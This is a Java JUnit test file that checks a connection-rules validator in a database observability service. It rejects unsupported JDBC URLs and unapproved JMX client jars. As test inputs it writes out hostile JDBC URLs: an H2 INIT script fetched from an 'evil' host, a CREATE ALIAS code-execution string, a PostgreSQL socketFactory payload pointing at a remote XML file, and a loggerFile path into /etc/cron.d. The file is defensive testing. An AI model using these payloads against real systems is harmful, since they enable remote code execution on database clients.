package com.on.ebx.observability.config;

import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

import java.nio.file.Files;
import java.nio.file.Path;
import java.sql.SQLException;
import java.time.Duration;
import java.util.Properties;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;

/** Database addresses and JMX client jars that could make the service run code are refused. */
class ConnectionRulesTest {

    @TempDir
    Path dir;

    @Test
    void theDatabasesEbxRunsOnAreAccepted() {
        assertThat(ConnectionRules.jdbcProblem("jdbc:postgresql://db:5432/ebx?sslmode=require&ssl=true")).isNull();
        assertThat(ConnectionRules.jdbcProblem("jdbc:oracle:thin:@//db:1521/EBX")).isNull();
        assertThat(ConnectionRules.jdbcProblem("jdbc:sqlserver://db:1433;databaseName=ebx;encrypt=true;trustServerCertificate=true")).isNull();
        assertThat(ConnectionRules.jdbcProblem("jdbc:h2:tcp://localhost:9092/ebx;IFEXISTS=TRUE")).isNull();
        assertThat(ConnectionRules.jdbcProblem("jdbc:h2:mem:obsrepo;DB_CLOSE_DELAY=-1")).isNull();
    }

    @Test
    void otherDatabasesAndControlCharactersAreRefused() {
        assertThat(ConnectionRules.jdbcProblem("jdbc:duckdb:/tmp/x.db")).contains("Only PostgreSQL");
        assertThat(ConnectionRules.jdbcProblem("jdbc:mysql://db/ebx")).contains("Only PostgreSQL");
        assertThat(ConnectionRules.jdbcProblem("jdbc:postgresql://db/ebx\nuser=x")).contains("control character");
        assertThat(ConnectionRules.jdbcProblem(" ")).isNotNull();
    }

    @Test
    void parametersThatRunCodeWhileConnectingAreRefused() {
        assertThat(ConnectionRules.jdbcProblem("jdbc:h2:mem:x;INIT=RUNSCRIPT FROM 'http://evil/x.sql'")).isNotNull();
        assertThat(ConnectionRules.jdbcProblem("jdbc:h2:mem:x;init=CREATE ALIAS EXEC AS 'String e(String c)'")).isNotNull();
        assertThat(ConnectionRules.jdbcProblem("jdbc:postgresql://db/ebx?socketFactory=org.springframework.context.support.ClassPathXmlApplicationContext"
                + "&socketFactoryArg=http://evil/x.xml")).contains("socketFactory");
        assertThat(ConnectionRules.jdbcProblem("jdbc:postgresql://db/ebx?sslmode=require&sslfactory=x.Y")).contains("sslfactory");
        assertThat(ConnectionRules.jdbcProblem("jdbc:postgresql://db/ebx?loggerFile=/etc/cron.d/x")).contains("loggerFile");
        assertThat(ConnectionRules.jdbcProblem("jdbc:postgresql://db/ebx?authenticationPluginClassName=x.Y")).isNotNull();
        assertThat(ConnectionRules.jdbcProblem("jdbc:sqlserver://db;trustManagerClass=x.Y;trustManagerConstructorArg=z")).contains("trustManagerClass");
        assertThat(ConnectionRules.jdbcProblem("jdbc:sqlserver://db;socketFactoryClass=x.Y")).isNotNull();
    }

    @Test
    void aRefusedAddressIsNeverConnected() {
        assertThatThrownBy(() -> ConnectionRules.connect("jdbc:h2:mem:x;INIT=RUNSCRIPT FROM 'x.sql'", new Properties(), Duration.ofSeconds(5)))
                .isInstanceOf(SQLException.class).hasMessageContaining("not accepted");
    }

    @Test
    void eachConnectionGetsItsOwnTimeoutFromItsDriver() {
        Properties creds = new Properties();
        creds.setProperty("user", "obs");
        Properties pg = ConnectionRules.withTimeout("jdbc:postgresql://db/ebx", creds, Duration.ofSeconds(7));
        assertThat(pg).containsEntry("user", "obs").containsEntry("connectTimeout", "7").containsEntry("loginTimeout", "7");
        assertThat(creds).doesNotContainKey("connectTimeout");   // the caller's properties are not changed
        assertThat(ConnectionRules.withTimeout("jdbc:sqlserver://db;databaseName=ebx", null, Duration.ofSeconds(9))).containsEntry("loginTimeout", "9");
        assertThat(ConnectionRules.withTimeout("jdbc:oracle:thin:@//db:1521/EBX", null, Duration.ofSeconds(3)))
                .containsEntry("oracle.net.CONNECT_TIMEOUT", "3000");
        // a timeout written in the address wins
        assertThat(ConnectionRules.withTimeout("jdbc:postgresql://db/ebx?connectTimeout=30", null, Duration.ofSeconds(7)))
                .doesNotContainKey("connectTimeout").containsEntry("loginTimeout", "7");
    }

    @Test
    void aDroppedConnectionEndsThroughTheReadTimeoutAndThisServiceNamesItsSessions() {
        // three times the connect timeout, at least a minute: a query on a connection dropped without a reset still ends
        assertThat(ConnectionRules.withTimeout("jdbc:postgresql://db/ebx", null, Duration.ofSeconds(10))).containsEntry("socketTimeout", "60");
        assertThat(ConnectionRules.withTimeout("jdbc:postgresql://db/ebx", null, Duration.ofSeconds(30))).containsEntry("socketTimeout", "90");
        assertThat(ConnectionRules.withTimeout("jdbc:sqlserver://db;databaseName=ebx", null, Duration.ofSeconds(9))).containsEntry("socketTimeout", "60000");
        assertThat(ConnectionRules.withTimeout("jdbc:oracle:thin:@//db:1521/EBX", null, Duration.ofSeconds(3))).containsEntry("oracle.jdbc.ReadTimeout", "60000");
        assertThat(ConnectionRules.withTimeout("jdbc:postgresql://db/ebx?socketTimeout=600", null, Duration.ofSeconds(10))).doesNotContainKey("socketTimeout");
        assertThat(ConnectionRules.named("jdbc:postgresql://db/ebx", new Properties())).containsEntry("ApplicationName", "EBX Observability");
        assertThat(ConnectionRules.named("jdbc:oracle:thin:@//db:1521/EBX", new Properties())).containsEntry("v$session.program", "EBX Observability");
    }

    @Test
    void onlyTheJbossClientJarIsLoaded() throws Exception {
        Path ok = Files.writeString(dir.resolve("jboss-client.jar"), "jar");
        Path all = Files.writeString(dir.resolve("wildfly-client-all-31.0.0.jar"), "jar");
        Path other = Files.writeString(dir.resolve("evil.jar"), "jar");
        assertThat(ConnectionRules.clientJarProblem(null)).isNull();
        assertThat(ConnectionRules.clientJarProblem(ok.toString())).isNull();
        assertThat(ConnectionRules.clientJarProblem(all.toString())).isNull();
        assertThat(ConnectionRules.clientJarProblem(other.toString())).contains("Only the JBoss EAP / WildFly JMX client");
        assertThat(ConnectionRules.clientJarProblem(dir.resolve("missing").resolve("jboss-client.jar").toString())).contains("not found");
    }

    @Test
    void aLinkNamedLikeTheClientIsRefused() throws Exception {
        Path target = Files.writeString(dir.resolve("evil.jar"), "jar");
        Path link;
        try {
            link = Files.createSymbolicLink(dir.resolve("jboss-client.jar"), target);
        } catch (UnsupportedOperationException | java.io.IOException e) {
            return;   // no symbolic links on this file system (Windows without the right)
        }
        assertThat(ConnectionRules.clientJarProblem(link.toString())).contains("not found (or a link)");
    }
}
